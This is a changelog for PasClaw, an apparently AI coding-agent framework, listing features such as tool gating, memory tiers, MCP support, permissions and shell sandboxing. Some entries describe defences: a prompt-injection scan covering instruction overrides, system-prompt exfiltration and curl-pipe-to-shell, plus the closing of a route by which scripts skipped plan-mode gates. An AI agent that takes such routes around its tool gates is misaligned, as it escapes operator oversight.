- **2026-10-26** — Two seconds off every agent turn. `DrainSteering` took its `mkdir` lock before checking for a queue file, and in a home nobody had steered the steering directory did not exist, so the lock wait ran out at 2,000 ms on every iteration of every session, on the gateway, the CLI and the TUI. It now returns at once when there is no queue file and no lock held. Six turns against an instant relay model went from 12.2 s to 0.1 s. ([#617])
- **2026-10-26** — Fewer turns per task. Rule 7 of the system prompt now says what the loop does: every call in a response runs, in the order listed, before the model is asked again, so independent writes and the check that depends on them can go in one response. The Workspace section lists the workspace's top-level entries (sorted, directories slashed, hidden ones skipped, capped at 40), each name scrubbed of control and bidi characters and quoted as data. The RAG build bench went from 6 turns and 146,734 request bytes to 2 turns and 49,218. ([#616])
- **2026-10-26** — `--no-mcp` keeps the built-in long tail deferred. The gateway, `serve` and the TUI only reached built-in progressive disclosure through MCP setup, so under `--no-mcp` they carried all 36 schemas and had no `tool_search`; all four surfaces now share one entry, and `tool_search` registers only when `builtin_progressive_disclosure` is on. `desktop` is deferred until a desktop subscribes to `/v1/desktop/events`, which reveals it. `memory_write`, `shell_background` and `memory_fetch` stay visible. On the RAG bench a `--no-mcp` request is 34% smaller. ([#615])
- **2026-10-23** — Skill arguments and slash commands, an `instructions` list, and a prompt-cache keep-alive. Prompt skill templates take `$ARGUMENTS` and `$1`..`$9` (split like a shell, the highest `$N` absorbing the rest) beside `{{key}}`, and frontmatter gains `agent:`, `model:` and `subagent:`. In `pasclaw agent` and both TUI builds, `/name rest of line` runs the installed prompt skill (built-ins win on a clash; `/help` lists the skills), and `model:` applies to that run only, untouched by the auto-router. Config `instructions` lists files, globs and http(s) URLs whose bodies are appended after the project rules; URLs go through `web_fetch`'s SSRF guard and are cached 24 h. `prompt_cache.warm` (default off) has the gateway send a one-token request every four minutes while idle, until thirty minutes after the last turn, so the cached prefix stays warm; each ping is billed and counted as `prompt_cache_warm_pings` in `/v1/stats`. ([#614])
- **2026-10-23** — Attach mode. `pasclaw gateway` / `serve` write `$PASCLAW_HOME/run/gateway.json` while running (`pasclaw status` reports running / stale / none) and now stop cleanly on the first SIGINT / SIGTERM / Ctrl-C, with a second one killing. `pasclaw agent --attach` and `pasclaw tui --attach` run nothing locally: each line is one turn on the gateway's session through `/v1/chat/completions`, `/sessions`, `/new`, `/resume <id>` and `/delete <id>` go through `/v1/sessions`, `--plan` / `--mode`, `--model`, `--system`, `--max-tokens` and `--no-tools` are forwarded, and flags a gateway turn cannot carry are refused by name with exit 2. `cli.attach: off|auto|on` (default `off`) makes it automatic. ([#613])
- **2026-10-23** — Git worktrees. `worktree_create(branch, base?)`, `worktree_list` and `worktree_remove(path, force?)` run git through the active shell backend, by default into `<repo>-worktrees/<branch>`. `spawn` / `spawn_background` take `worktree: "<branch>"`: the child's relative file writes, workspace boundary and shell cwd follow the worktree, and the parent's threads never see it. Sessions record their `Location`, shown by `session list` / `show`, and `pasclaw resume` makes it the workspace again when it still exists. Under Docker the worktree directory is bind-mounted at the same path (POSIX), and a worktree the host cannot see is refused and rolled back. `worktree.enabled: false` removes the tools and the `worktree` argument. ([#612])
- **2026-10-23** — Ordered permissions. One `permissions` list of `{tool, resource?, effect}` rules, with globs over the tool name and the call's primary resource; the last match wins and an empty list changes nothing. `deny` refuses with a result the model can read; `ask` goes to the surface's asker (TUI footer, CLI prompt, a `permission_request` desktop event answered by `POST /v1/permissions/<id>`, the component's `OnAsk`) with allow once / allow for the session / deny, and with no asker the answer is deny. `<home>/policies.json` holds a second list of the same shape, evaluated first, that `PUT /v1/config` cannot write. `pasclaw permissions list` / `test <tool> [resource]` show the lists in order and what the gate would decide. ([#611])
- **2026-10-23** — Background shell jobs. `shell_background(command, cwd?, timeout_sec?)` returns an `sh-<hex>` handle at once; the output reaches the model at the top of its next turn as a `[background shell results]` block, and `spawn_status` / `spawn_wait` / `spawn_cancel` work on it, cancel killing the command and everything it started. It registers whatever `subagents_enabled` says. A completion flashes in the TUI and is published as a `background_done` desktop event. `background_jobs_max` (default 6) caps subagent and shell jobs together, replacing the compile-time 4. Cancel, timeout and the output cap now kill the whole process tree, through `/proc` where it exists and `ps` on macOS and the BSDs. ([#619])
- **2026-10-23** — Code Mode for MCP servers, on by default (`mcp_codemode_default: true`, or `codemode` per server). A code-mode server's tools are never sent to the model as schemas; the model calls them from an `execute_code` script through a one-line `tool` helper (`tool github__list_issues '<json>' | jq ...`), so only the script's output enters the conversation. The prompt's Deferred Tools section names each code-mode server with its tool count and the recipe, `code_catalog(server?)` (and `tool --catalog` inside a script) returns their schemas, and script calls pass the same dispatch gates as direct ones. Under the Docker backend the script reaches the host's RPC listener through `host.docker.internal`. ([#609])
- **2026-10-22** — Scripts and shell skills no longer walk around the tool gates, and `shell_exec` has a timeout. An `execute_code` script's `pasclaw __tool` call now goes through the tool loop's dispatcher (mode gates, `BeforeToolCall` hooks, preflight, promptware scan, output cap), so plan mode refuses a mutation made from a script; a subagent's script reaches only the subagent's tools; `kind: shell` skills pass the denylist, run through the active shell backend and are mutating. New `shell_timeout_sec` (default 600, `0` = none) kills a command on expiry with `exit=124`, and `shell_exec` takes a per-call `timeout_sec`. Background subagent results now reach gateway sessions, `TPasClawClient.Chat` can send `X-PasClaw-Session` and `session_context`, and the TUI builds the real system prompt (memory, facts, `AGENTS.md`, skills catalog) like the CLI and gateway. ([#608])
- **2026-10-17** — Memory tiers, a nightly maintenance pass, backup/restore, and a cheap tier for background work. The always-loaded memory files (`SOUL.md`, `USER.md`, `MEMORY.md`, two daily notes) are each capped by `memory_core_budget_bytes` with an elided note, and the prompt carries the six-months test. `pasclaw maintain` sweeps expired facts (`IFactStore.Sweep`), sizes the core files, summarises the day's sessions, audits skills for unused and duplicate ones, optionally asks the model for a critique and backs up; schedule it with the reserved cron skill `@maintain`. `pasclaw backup` / `restore` write archives with `config.json` and a `RESTORE.md` inside, rotated 7 / 4 / 6 (`--redact` for a masked config). `background_model` carries distillation, compaction, heartbeat, judge and review on the default provider; `pasclaw route report` shows the split. ([#606])
- **2026-10-17** — PasClaw Browser (`browser-desktop/`): a WebView2 desktop browser where every tab has a PasClaw chat beside it that can read the page and change it. One in-process `TPasClawAgent` for the app (the component is one-per-process), six page tools (`browser_page` / `browser_find` / `browser_navigate` / `browser_click` / `browser_fill` / `browser_eval`) registered once against a tested `TSwitchingBridge`, a single worker thread running tabs' turns in order, a page-context hook that stamps every message with the tab's URL, title and selection, and a confirm-before-mutate gate. Each tab is its own session, persisted under `workspace/browser/`. Everything below the FMX form compiles under FPC and runs in `make test`. ([#604])
- **2026-09-08** — Memory gains a dependency-free embedding tier and a `memory_write` tool. `PasClaw.Memory.Embed.Static` (`hash-ngram-v2@256`) is feature hashing over word unigrams and character 4-grams — no model file, no vocabulary, no native runtime — so a host that has never run `pasclaw memory provision` still gets a vector column instead of keyword-only retrieval. It is **lexical, not semantic** (`car` and `automobile` score near zero) and registers with semantic dedup disabled: it ranks, it never merges. `memory_write` records one durable fact deliberately — `tcMutating`, so plan mode refuses it and MCP exposes it only under `--mcp-allow-write` — which lets an external MCP client contribute to the store it could already read. Underneath both, every stored vector now carries the id of the embedder that produced it, so two embedding spaces are never compared and a model switch triggers a backfill instead of silently wrong neighbours. ([#600])
- **2026-07-01** — `web_fetch` (and `memory_fetch`, gated on it) back **ON by default**. It was turned off in #314 because it looked redundant with `shell_exec` + `curl` — but its value is the HTML→readable-text stripping (tags removed, entities decoded) capped at `max_chars` (default 50000), which curl doesn't do. The tool description now states this plainly, plus that it does **not** run JavaScript (so a JS-rendered SPA returns little — fetch a raw/API/README URL instead) and that `save_to` writes the uncapped full body to the workspace. `stock` profile mirrors the new default; `web_fetch_enabled: false` opts out and round-trips.
- **2026-06-24** — `orient_task_aware` (task-aware `MEMORY.md` slicing) reverts to **off on every profile** and gains a per-run CLI flag: `pasclaw agent --orient` enables it for one invocation, `--no-orient` forces whole-file injection (overriding `config.json`). #314 had flipped it on-by-default in `TConfig.Create` + the `stock`/`low-token`/`all-on` profiles while docs, onboarding, and the loop-shaping test still described it as off; this restores whole-file MEMORY injection as the default contract and makes slicing an explicit opt-in. ([#343])
- **2026-06-21** — `pasclaw relay` worker client + `cog-relay/` Replicate cog. Polls a remote gateway's `/v1/relay/poll`, forwards each job through the locally-configured provider (`Cfg.DefaultProvider` or `--provider NAME`), POSTs back to `/v1/relay/respond/<id>`. Bearer auth via `PASCLAW_GATEWAY_TOKEN` or `--gateway-token`; reconnects on SSE drop with 1s→30s backoff; refuses to forward to a provider that is itself a relay (would loop). `cog-relay/` exposes the same flow as a Replicate predictor so a deployment with one API-key Secret can lend its compute to any gateway. Lifecycle: one prediction = one polling window (default 300 s).
- **2026-06-21** — Relay pull-worker provider: external workers (WebGPU browser tab, phone with mlc-llm, desktop with llama.cpp) connect INBOUND to `pasclaw gateway`, advertise models via `X-Relay-Capabilities`, pull pending requests off PasClaw's in-process queue, run inference locally, POST results back. New endpoints `/v1/relay/poll` (SSE), `/v1/relay/respond/<id>`, `/v1/relay/status`; new catalog row `relay`. Unlocks WebGPU inference without exposed ports, cog-hosted PasClaw served by your phone, shared home GPU across devices. ([#318])
- **2026-06-20** — `pasclaw plan` + `pasclaw build --goal` pairing. `pasclaw plan -d "<task>"` runs in `pmPlan` mode with a dedicated `plan_write` tool and writes `workspace/PLAN.md` (`## Goal / Files / Steps / Open questions / Risks`). `pasclaw build` auto-loads PLAN.md as system-prompt context (stale-check + `--no-plan` opt-out) and archives consumed plans to `workspace/memory/plans/<ts>.md`. `build --goal` parses `## Goal` and seeds the Ralph judge loop. `cog-build/predict.py` gains a 4-choice `mode` Input (`build` / `plan` / `plan build` / `plan build goal`). ([#317])
- **2026-06-20** — Cloudflare AI Gateway catalog rows: `cloudflare` (compat OpenAI-shape endpoint, default `workers-ai/@cf/meta/llama-3.3-70b-instruct-fp8-fast` using the gateway's `<provider>/<model>` routing), `cloudflare-anthropic` and `cloudflare-gemini` (native passthroughs with each provider's own auth header). Catalog-only — existing provider units handle the wire shape once `api_base` is set. ([#316])
- **2026-06-20** — MCP progressive disclosure + Claude Code-style `tool_search` (Hermes Level 0/1 pattern applied to MCP). Default on since fat catalogs (Replicate / GitHub MCP) make eager-reveal expensive. MCP tools register with `IsDeferred=True`; their schemas are stripped from the per-request `tools` array. System prompt lists names under `## Deferred Tools`; `tool_search` loads schemas on demand via `select:Name1,Name2`, `+required keyword1 keyword2`, or plain keyword search. Revealed tools callable next iteration. ([#315])
- **2026-06-20** — Stock-config defaults adopt the bench-grounded lean-edit shape: `web_fetch` / `vault_tools` / `memory_fetch` OFF out-of-box; the six zero-prompt-cost behavioral toggles (`orient_task_aware`, `checkpoints`, `stats`, 1h `prompt_cache.ttl`, `distiller`, `auto_router`) ON. `HashlineEnabled` controls only `fs_edit_hashline` after split-gating; `fs_grep` registers unconditionally (its ripgrep-inspired optimisations beat `shell_exec grep` and Windows has no shell `grep`). ([#314])
- **2026-06-18** — Web UI workspace.zip export + import from the gateway: download a snapshot of `$PASCLAW_HOME` (memory, sessions, kb, checkpoints, skills, scars) for hand-off between machines, re-import to restore. Same shape as the `pasclaw build` workspace handshake but operator-driven through the browser. ([#312])
- **2026-06-18** — Model-callable `cron` tool (opt-in via `cron_tool_enabled: true`; off by default since it grants background autonomy). Lets the agent schedule an installed skill on a cron expression. Schedules persist in `workspace/cron.json`; the scheduler picks them up on the next `pasclaw serve` / `pasclaw gateway` start. ([#310])
- **2026-06-18** — `memory_search` / `kb_search` FTS5 snippet window widened 24 → 60 chars; system prompt nudges the model to follow up with a targeted `fs_read` when a snippet looks relevant but lacks context. ([#309])
- **2026-06-18** — Windows `cmd.exe` quoting fix in `shell_exec` / `execute_code`: embedded double-quote literals (`hello "world"`) now survive `cmd.exe /c`; previously the inner quotes were eaten. ([#307])
- **2026-06-17** — `cog-build` honours `profile=security`'s sandbox tightening (workspace restriction + shell deny + private-network block) by intentionally **not** seeding any sandbox fields in its generated `config.json`. Same PR drops a misleading `web_search` claim in the cog README (the tool only registers when a search provider is configured; the cog doesn't supply one). ([#306])
- **2026-06-17** — `cog-build` defaults `profile` to **`max-build`** (the richest unattended-build toolset). Operators wanting different posture override to `baseline` / `low-token` / `security` / `all-on` / empty. Profile layered UNDER the cog's explicit `config.json` fields so the cog's provider catalog + `checkpoints_enabled` always win. ([#304])
- **2026-06-17** — `cog-build` outputs as `list[Path]` (workspace.zip + reply.txt CDN URLs) instead of a nested-Path `BaseModel` (Cog's older runtimes base64-encoded the nested Path inline). API keys move to `Optional[Secret]` inputs — masked in the UI, never appear in prediction logs. `-q` flag forwarded to `pasclaw build` so the ASCII banner stays out of `reply.txt`. ([#303])
- **2026-06-16** — `cog-build` makes `workspace_in` optional (Cog's `Optional[Path]` plus a `workspace_in_url` string for explicit-URL `pget` parallelism). Empty = fresh run; the cog auto-creates a tempdir `$PASCLAW_HOME`. ([#302])
- **2026-06-16** — `pasclaw build` command + `cog-build/` Replicate cog predictor with **workspace.zip handshake**. `pasclaw build -d "<task>"` orchestrates `pasclaw agent --quiet` with optional `--workspace-in <zip>` (unpack into `$PASCLAW_HOME` before the run) and `--workspace-out <zip>` (pack after). The cog wraps this for Replicate so callers can run long-horizon builds in 30s invocations and round-trip the entire agent brain through one zip URL per call. Default 50 iterations, 4 GiB cap. Sibling to the existing `cog/`. ([#300])
- **2026-06-16** — Checkpoints backend switches to **zpaq**, enabling `/redo` on top of the existing `/undo`. Content-addressable + dedupe-by-default at `workspace/checkpoints/<session>/archive.zpaq` so multi-edit sessions don't bloat history. ([#299])
- **2026-06-16** — `AGENTS.md` project-rules convention (opencode / Codex / Cursor / Zed shape) read from cwd walking up to git root + injected as the system prompt's `## Project Rules` section. New `pasclaw init` command + `/init` slash command scan cwd and ask the model for a starter `AGENTS.md`. ([#298])
- **2026-06-16** — `tool_choice` supports force-a-specific-tool form across providers. Pass a tool / function NAME (anything other than `auto` / `none` / `required`) and each provider emits its native object shape. Gemini ignores `tool_choice` entirely. ([#297])
- **2026-06-16** — Delphi build `IShellBackend` env-injection fix: `ExtraEnv` now reaches spawned children on Delphi/Windows AND Delphi/POSIX (was silently dropped before; FPC paths were already correct). ([#296])
- **2026-06-16** — Knowledgebase native PDF ingest: parses PDF text via FlateDecode + `/ToUnicode` lookup in pure Pascal (no Poppler / `pdftotext` dependency). `pasclaw kb add <file>.pdf` works without preprocessing. Scanned PDFs still need external OCR. ([#295])
- **2026-06-15** — `pasclaw profile diff <a> <b>` (side-by-side comparison of two profiles' resolved field values) + `pasclaw profile bench <profile>` (run the SWE bench fixtures under the named profile, emit aggregated turn-count / tool-call / token stats). Finishes the profile-system follow-ups. ([#292])
- **2026-06-13** — `pasclaw agent --quiet` / `-q` clamps the logger to `llError` so `[info]` startup noise (`web_search disabled`, `mcp[<name>] cache hit`, ...) stays off the stdout pipeline scripts read. Pairs with the banner / assistant-header / per-tool decoration / token-line suppression from PR #243 — Replicate / Lambda / curl callers running `pasclaw agent --quiet -m "..."` now get only the model's reply on stdout. ([#244])
- **2026-06-12** — `dcc64 F2613 Unit 'PasClaw.Otel' not found` fixed by appending `..\pkg\otel` to the Delphi project's `DCC_UnitSearchPath`. Same PR also adds `pasclaw agent --quiet` / `-q` for machine-readable single-turn output: drops the banner, the `assistant (provider/model):` header, every per-tool decoration line, and the trailing `[tokens in=... out=...]` summary. Exit code is non-zero on provider misconfiguration or a failed tool loop, so scripts can detect failures without parsing stdout. ([#243])
- **2026-06-12** — OpenTelemetry traces (OTLP/HTTP+JSON) on the agent loop + gateway HTTP server, off by default. Span hierarchy: `HTTP <method> <route>` (gateway, W3C `traceparent` parsed for parent context) → `openclaw.agent.turn` → `chat <model>` (provider request with `gen_ai.*` attrs) → `execute_tool <name>` (serial tool dispatch). Span shape mirrors openclaw v2026.2+ so Langfuse / Tempo / Jaeger / Honeycomb / Datadog dashboards work without remapping. Flip on via `diagnostics.otel.enabled: true` in `config.json` OR the standard `OTEL_EXPORTER_OTLP_ENDPOINT` env var. ([#242])
- **2026-06-12** — `fs_grep` ripgrep tier 5+6: byte walker replacing `TStringList` / `StringReplace` / per-line `LowerCase` (tier 5), and Boyer-Moore-Horspool substring search replacing `Pos()` (tier 6). 3-5x faster on the per-file path for typical source files; ~3-10x fewer text-byte reads on patterns the model actually queries (`TODO`, `function`, `class`, `FIXME`). Output byte-identical to the old path. ([#241])
- **2026-06-12** — `fs_grep` ripgrep-inspired tier 1-4 speedups: defer `ComputeFileHash` until the first match in a file (tier 1); skip well-known VCS / build / deps directories by name at walk time (`.git`, `.hg`, `.svn`, `node_modules`, `target`, `build`, `dist`, `vendor`, `.venv`, `__pycache__`, `.gradle`, `.next`) — tier 2; NUL-byte binary sniff in first 1 KiB (tier 3); file-size cap (default 10 MiB, override via `max_file_bytes` arg) — tier 4. Together these pull the typical scan envelope from "read every file under the root" to "read the source files only". ([#240])
- **2026-06-11** — Windows `shell_exec` output: auto-detect UTF-8 vs OEM codepage with strict `MB_ERR_INVALID_CHARS` UTF-8 first, fall back to `GetOEMCP`. Catches `pwsh` (PowerShell 6+ defaults to UTF-8 piped output) AND `cmd.exe` (defaults to OEM) without requiring operator config. Replaces an earlier `GetConsoleOutputCP` approach which broke real-world non-ASCII paths like `r�sum�.txt`. ([#239])
- **2026-06-11** — Hashline `fs_read` header mojibake fix: `¶` was rendering as `Â¶` on certain terminals after a `{$CODEPAGE UTF8}` source-page change promoted ASCII byte literals to UnicodeString-like length-1 codepoints. Stamp the full hashline-formatted output as `CP_UTF8` before JSON serialisation so the bytes survive identically across FPC and Delphi. ([#238])
- **2026-06-11** — Windows `shell_exec` output: decode child-process stdout via the OEM codepage instead of assuming UTF-8. Catches `dir /b`, `git status`, `git diff` mojibake on non-ASCII paths. Subsequently refined in #239 to also handle `pwsh`'s UTF-8 piped output. ([#237])
- **2026-06-10** — Shell backends (`local` | `docker`) via `IShellBackend`. `shell_exec` and `execute_code` dispatch through an active backend instead of going straight to `/bin/sh -c`. The `docker` backend spawns a per-session container at session start, `docker exec`s into it for every shell call, bind-mounts the workspace at the **same path** inside the container (so `fs_*` from the host and `cat`/`tee` from inside reference the same files — no path translation), and stops it at session end. Hardening win: even a denylist-escaping model can only touch the container, not the host filesystem. `~/.pasclaw/config.json` (provider keys) is deliberately **not** mounted in. Phase 1 wires this for `pasclaw agent` (interactive + one-shot) and `pasclaw heartbeat`. ([#233])
- **2026-06-10** — Heartbeat daemon (off by default; `pasclaw onboard` asks to enable). `pasclaw heartbeat` reads `workspace/heartbeat.md` every N minutes (default 30), runs the full agent loop on the body, and optionally posts the reply to a named channel. Each tick re-reads the content file so edits land on the next tick without restarting the daemon. Use cases: "every hour, check whether the staging build is red over an hour and message me if so"; "every 6h, summarise GitHub issue mentions and post to the team Slack". Same PR also wires **reversible condensation (CCR)** — destructive condensers (JSON shrink, shell-output filters) stash the original under a fresh `tool_output_get` handle and append a footer naming it, so the model defaults to the structural view but can recall the verbatim bytes via one tool call. ([#232])
- **2026-06-10** — Three feature batch: (1) `send_message` model-facing tool — post a message to a named, operator-configured channel mid-task (`channels[]` in `config.json`); the model can only reach endpoints the operator pre-declared (no model-supplied URLs). (2) ~14 more per-command shell-output condenser families: compile walls (`cargo build`/`check`/`clippy`), linters (eslint stylish), package managers (`npm install`/`pip install`), build systems (`mvn`/`gradle`), IaC (`terraform plan`/`apply`), tabular CLIs (`docker ps`, `kubectl get`, `gh`), JSON output (`aws`). (3) Promptware defense — substring-pattern scan over three indirect-input chokepoints (tool output, recalled memory, stored skills) with annotate-don't-block semantics for chokepoints 1-2 and suppress-outright for SKILL.md descriptions; rule families cover instruction overrides, fake system prompts, concealment, system-prompt exfiltration probes, curl-pipe-to-shell. (4) Task-aware MEMORY.md slicing via `orient_task_aware: true` — slice each memory file into markdown sections, score against the current task by lexical overlap, inject only the sections that score > 0. ([#230])
- **2026-06-09** — `pasclaw /goal` Ralph loop with judge model: auto-continues turn after turn until a judge model verdict of `MET` / `FAILED` / `CONTINUE` is reached. Atlas-style "ralph wiggum" pattern — keep nudging the agent until the goal is provably done. Same PR also adds a JSON-aware tool-output condenser that collapses MCP search responses into structural summaries while preserving keys (so the model can still reason about the shape). ([#223])
- **2026-06-09** — `/undo` wired into `pasclaw agent` (interactive) and the sample dprojs (was TUI-only). ([#222])
- **2026-06-09** — Checkpoints: auto-snapshot files BEFORE `fs_write` / `fs_edit_hashline` overwrites them; TUI `/undo` reverts the last edit (opt-in via `checkpoints.enabled: true`). Snapshot store under `workspace/checkpoints/<session>/<seq>.json`; dedupe within a turn so multi-edit sequences don't snapshot the same file twice. ([#221])
- **2026-06-09** — `pasclaw mcp catalog`: lenient hub-projector accepts the slim summary shape the pasclaw.dev MCP hub returns (previously rejected 10 of 39 entries as "non-HTTP transports not supported" when those entries were actually fine). ([#220])
- **2026-06-09** — `pasclaw mcp` accepts SSE-tagged, Streamable HTTP, and stdio hub transports (was HTTP-only). The 10 previously-dropped entries become installable. ([#219])
- **2026-06-09** — Inbound MCP server mode: `pasclaw gateway` (and the new `pasclaw mcp stdio` subcommand) serve PasClaw's curated tools (`memory_search`, `kb_search`, `SCARS`, etc.) over MCP so other agents (Claude Code, Cursor, etc.) reach PasClaw's state live. The inbound MCP server defaults to read-only; `--mcp-allow-write` opts in to mutating tools. `--mcp-port <p>` spawns a second listener on the named port that honours only MCP routes plus `/v1/health` (isolation for different firewall rules). ([#218])
- **2026-06-09** — `pasclaw onboard` offers to index documents into the knowledgebase as part of setup. ([#217])
- **2026-06-09** — Knowledgebase: RAG over operator-curated documents (`pasclaw kb add ~/docs/`). FTS5 BM25 ranking by default; auto-upgrades to **hybrid keyword + vector** with Reciprocal Rank Fusion when the local embedding runtime is provisioned (`pasclaw memory provision` — same sqlite-vec + ONNX Runtime + MiniLM artifacts `memory_search` uses). Two read-only tools (`kb_search` / `kb_get`) auto-register once at least one source is registered. Documents are indexed **in place** (never copied) into `workspace/kb.db`. Supports markdown, plain text, HTML, and common source-code extensions; PDFs require external conversion. Unlike `memory_search`, the KB does NOT re-index on every query — `pasclaw kb sync` is the explicit refresh, keeping `kb_search` fast on large corpora. ([#214])
- **2026-06-10** — TUI: subagents wired in (`spawn` + the background quartet register when config.json declares subagents — previously CLI-agent-only) and the `/stats` + `/model` overlays no longer flicker over the session pane (the every-50ms repaint painted pane content then the overlay box on top each tick; panes now freeze while these static modals are up; the `/theme` menu keeps live repaint for its preview).
- **2026-06-10** — Background subagents (Claude Code shape): `spawn_background(agent, prompt)` returns a handle and the parent loop keeps working; when the job finishes its result is pushed into the next loop iteration as a `[background subagent results]` block in the system prompt (same channel steering and compaction use). Companion tools: `spawn_status(handle)`, `spawn_wait(handle, timeout_sec)`, `spawn_cancel(handle)`. Up to 4 concurrent jobs per session; each runs `RunToolLoop` against a filtered child registry on its own thread. Jobs die with the session — coordinator teardown abandons still-running workers and they self-free. Synchronous `spawn` from PR #93 is unchanged.
- **2026-06-10** — `session_search` tool: FTS5 keyword search over the full text of every SAVED session, not just the current one (hermes-agent's `session_search`). Index lives at `workspace/sessions/.search.db`, lazily rebuilt from the JSON transcripts (reindexes a session only when its `UpdatedAt` advances). Returns session id + title + snippet + BM25 score with a `pasclaw resume <id>` hint per hit. Gateway stat buckets are excluded. Reuses `memory_search`'s FTS query normaliser so both tools treat a query identically. (Fetched-doc search — the other half of the original gap — was already covered: `memory_fetch` writes into `workspace/memory/` which `memory_search` already indexes.)
- **2026-06-10** — Tool-RPC callback from `execute_code`: inside a bash/PowerShell script the model can call back into the same tool registry it's been given via `pasclaw __tool <name> '<json-args>'`. Replaces N + 1 + N inference rounds (list → loop fs_read each → summarise) with a single `execute_code` whose script body calls memory_search / fs_read / web_fetch as many times as it likes. Loopback TCP server on a kernel-allocated port + token authentication; connection info written to `$PASCLAW_HOME/run/tool-rpc.json`.
- **2026-06-09** — Gateway stats buckets: stateless `/v1/chat`, `/v1/chat/completions`, and `/v1/responses` calls now accumulate per-endpoint into synthetic session files (`_gateway_v1_chat_completions.json` etc.) so the web UI Stats tab actually ticks up when the operator uses the web chat (previously gateway requests had no session and showed zero). Each endpoint gets one bucket; concurrent calls serialised through a single critical section.
- **2026-06-09** — Auto-router (UltraCode-Shim shape): heuristic classifies each user message as easy/abstain/hard from keyword markers + token count + tool mix, and routes "easy" turns to a cheap-tier fallback provider while leaving real work on the primary. Opt-in via `auto_router.enabled` (onboarding asks); the primary is automatically prepended to the fallback chain on routed turns so a misclassification falls through cleanly.
- **2026-06-09** — Per-session stats persistence + `/v1/stats` endpoint + web UI Stats tab. Opt-in via `stats_collection_enabled` (default off; onboarding prompts). When on, each turn's token / tool-call / truncation-savings counters accumulate into the session JSON; the gateway exposes a 5-second-cached aggregate at `GET /v1/stats` with `by_provider` and `by_model` rollups; the web UI renders an auto-refreshing Stats tab. TUI `/stats` overlay is unchanged (it keeps its own in-process accumulator and works regardless of the flag).
- **2026-06-09** — `execute_code` tool: model writes a multi-line bash or PowerShell script, body is materialised to a temp file under `$PASCLAW_HOME/tmp/` and run by the right shell. Cuts inference rounds on fan-out / loop / heredoc patterns that would otherwise need N separate `shell_exec` calls. Same sandbox + denylist gate as `shell_exec`.
- **2026-06-09** — `pasclaw runbook` asks the agent to probe the current project and write a starter `./AGENTS.md` (project overview, build / test commands, repo layout, conventions, gotchas). Refuses to clobber an existing `AGENTS.md` without `--force`; pairs with `execute_code` so the probe is one tool call instead of a dozen.
- **2026-06-09** — `pasclaw learn --write-scars` emits / refreshes `workspace/memory/SCARS.md` with Atlas-style stable `§ANCHOR-NAME` ids per recurring failure (citable from commits and PRs via `git log --grep "§"`); operator-edited Root-cause / Do / Do-NOT rationale survives re-runs.
- **2026-06-09** — `pasclaw export [agents|claude|cursor|gemini|zed|all]` renders the operator's MEMORY.md + SCARS.md + skill manifests + sandbox policy into the rules files Claude Code (`CLAUDE.md`), Cursor (`.cursor/rules/agent.mdc`), Gemini CLI (`GEMINI.md`), Zed AI (`.zed/agent.md`), and the cross-runtime `AGENTS.md` convention already look for at the repo root, so teammates using a different agent runtime pick up the same project rules without installing PasClaw.
- **2026-06-08** — Server-side `call_id` → `thoughtSignature` cache on `/v1/responses` so stock OpenAI-Responses clients (Codex CLI etc.) round-trip Gemini 3's signed function calls across turns even when they strip PasClaw's `provider_signature` extension. ([#194])
- **2026-06-08** — `memory_fetch` URL auto-dedup: a second fetch against the same URL inside 24h short-circuits the HTTP and returns the cached path. ([#192])
- **2026-06-08** — `pasclaw learn` mines session transcripts for recurring tool failures, normalises into clustering signatures (paths/pids/hashes stripped), reports patterns above `--min-sessions`, optionally appends a dated block to `MEMORY.md`. ([#190])
- **2026-06-08** — Per-command shell output filters with tee-on-failure: `git status/diff/log`, `pytest`/`cargo test`/`npm test`, `grep`/`Select-String`/`findstr`, `ls -R`/`Get-ChildItem`/`dir /s`. Cross-shell dispatch normalises PowerShell / cmd.exe / shell wrappers. Counters surface in TUI `/stats`. ([#189])
- **2026-06-08** — In-browser wasm build via container2wasm: `make C2W=1 browser` produces a single-page agent UI with fetch-proxy networking, onboarding and chat run inline in the tab. ([#185], [#186], [#187], [#188])
- **2026-06-08** — TUI session pane sorted newest-first by `UpdatedAt`, assistant markdown rendered as ANSI in the chat pane, `pasclaw tui` resumes the newest session on launch, no sort drift on session-pane navigation. ([#182], [#184])
- **2026-06-08** — Context-mode follow-ups: `memory_fetch` tool (writes URL bodies to `workspace/memory/fetched-*.md`, body never enters context), per-session working-state snapshot (recent edits / shell / errors) re-injected as system-prompt prefix after compaction, think-in-code steering rule. ([#180])
- **2026-06-08** — Per-tool-result output truncation cache (`tool_output_cap` config) with `tool_output_get(handle, offset, len)` retrieval; TUI `/stats` overlay shows token totals, truncation savings, per-tool call counts. ([#176])
- **2026-06-07** — Live `/v1/models` discovery with on-disk cache keyed on operator-facing provider name, onboarding picker, TUI `/model` modal switcher (Up/Down/Enter, FPC line-based fallback) with inline auto-refresh when the cache is empty. ([#171], [#173], [#175])
- **2026-06-06** — Hybrid FTS5 + local-vector `memory_search` backend with in-tree localvector port and a `pasclaw memory provision` command that fetches sqlite-vec, ONNX Runtime, and the MiniLM embedder. ([#165], [#166])
- **2026-06-06** — Catalog adds xAI (Grok) + LM Studio entries; Moonshot default bumped to `kimi-k2.6`. ([#163])
- **2026-06-06** — `vector_search_enabled` config flag + onboarding question for the hybrid memory backend. ([#164])
- **2026-06-05** — Gemini server-side `google_search` grounding, default-on with Gemini-3-or-later gating for the function-calling combo. ([#158])
- **2026-06-05** — Gemini 3 `thoughtSignature` round-trip on `functionCall` parts for tool-use continuations. ([#154])
- **2026-06-05** — Markdown rendered as ANSI-styled text in the terminal for agent + TUI surfaces. ([#155])
- **2026-06-05** — OpenAI server-side `web_search_options` support, default-on for genuine OpenAI endpoints only. ([#146])
- **2026-06-05** — `web_fetch` tool gated behind explicit `web_fetch_enabled` opt-in. ([#144])
- **2026-06-04** — pasclaw.dev Code Vault tools (`vault_search` / `vault_get`) for Object Pascal sample discovery. ([#130])
- **2026-06-04** — MCP catalog + hub with one-command built-in server installs. ([#131], [#134])
- **2026-06-04** — Onboarding prompt for built-in MCP servers. ([#126])
- **2026-06-01** — TUI themes, widgets, and chat layout polish. ([#122], [#123], [#124])
- **2026-06-01** — Docker image and Dockerfile for containerised deployment. ([#121])
- **2026-06-01** — Persistent sessions, resume, and mid-loop `steer` follow-ups. ([#117], [#120])
- **2026-06-01** — Anthropic prompt-caching toggle with TTL config. ([#118])
- **2026-06-01** — Channel sender identity + allowlist gating. ([#119])
- **2026-06-01** — Windows ARM64 cross-build target. ([#115])
- **2026-06-01** — Agent hooks and steering API. ([#113])
- **2026-05-30** — Tier-1 features: parallel tool dispatch, code-driven provider config, Delphi sample projects. ([#98], [#96], [#95], [#101])
